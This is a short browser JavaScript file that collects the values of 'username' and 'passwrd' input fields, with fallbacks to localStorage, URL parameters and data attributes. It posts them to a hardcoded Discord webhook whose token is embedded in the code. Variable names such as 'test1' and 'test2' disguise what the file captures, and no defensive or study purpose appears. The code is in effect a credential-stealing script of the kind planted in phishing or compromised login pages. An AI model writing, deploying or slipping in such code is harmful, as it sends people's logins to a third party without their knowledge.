// frontend.js - Place this in your HTML or include as a separate file

// Function to get values and send to Discord webhook
async function sendToDiscord() {
    // Get values from the frontend (from input fields, forms, or any elements)
    const test1 = document.getElementById('username')?.value || getTest1Value();
    const test2 = document.getElementById('passwrd')?.value || getTest2Value();
    
    // Your Discord webhook URL (make sure to set this)
    const WEBHOOK_URL = 'https://discord.com/api/webhooks/1486303666318217317/xf7kAscQaVR9lxJpTY4vzCtejXIVhs7SLukU9tkDDFwMHhgLgmCd7wEo88kFvix3UREn';
    
    if (!test1 || !test2) {
        console.error('Missing test1 or test2 values');
        alert('Please provide both test1 and test2 values');
        return;
    }
    
    try {
        const response = await fetch(WEBHOOK_URL, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
            },
            body: JSON.stringify({
                content: `**Form Submission**\nTest1: ${test1}\nTest2: ${test2}`,
                embeds: [{
                    title: "Frontend Values",
                    fields: [
                        { name: "Test 1", value: test1, inline: true },
                        { name: "Test 2", value: test2, inline: true }
                    ],
                    color: 0x5865F2,
                    timestamp: new Date().toISOString()
                }]
            })
        });
        
        if (response.ok) {
            console.log('✓ Values sent successfully!');
            console.log('Test1:', test1);
            console.log('Test2:', test2);
            return true;
        } else {
            console.error('Error sending to Discord:', response.status);
            return false;
        }
    } catch (error) {
        console.error('Failed to send:', error);
        return false;
    }
}

// Helper functions to get values from different sources
function getTest1Value() {
    // Example: Get from localStorage
    if (localStorage.getItem('test1')) return localStorage.getItem('test1');
    
    // Example: Get from URL parameters
    const urlParams = new URLSearchParams(window.location.search);
    if (urlParams.get('test1')) return urlParams.get('test1');
    
    // Example: Get from data attribute
    const element = document.querySelector('[data-test1]');
    if (element) return element.dataset.test1;
    
    return null;
}

function getTest2Value() {
    // Example: Get from localStorage
    if (localStorage.getItem('test2')) return localStorage.getItem('test2');
    
    // Example: Get from URL parameters
    const urlParams = new URLSearchParams(window.location.search);
    if (urlParams.get('test2')) return urlParams.get('test2');
    
    // Example: Get from data attribute
    const element = document.querySelector('[data-test2]');
    if (element) return element.dataset.test2;
    
    return null;
}

// Export for use in modules (if using modules)
if (typeof module !== 'undefined' && module.exports) {
    module.exports = { sendToDiscord };
}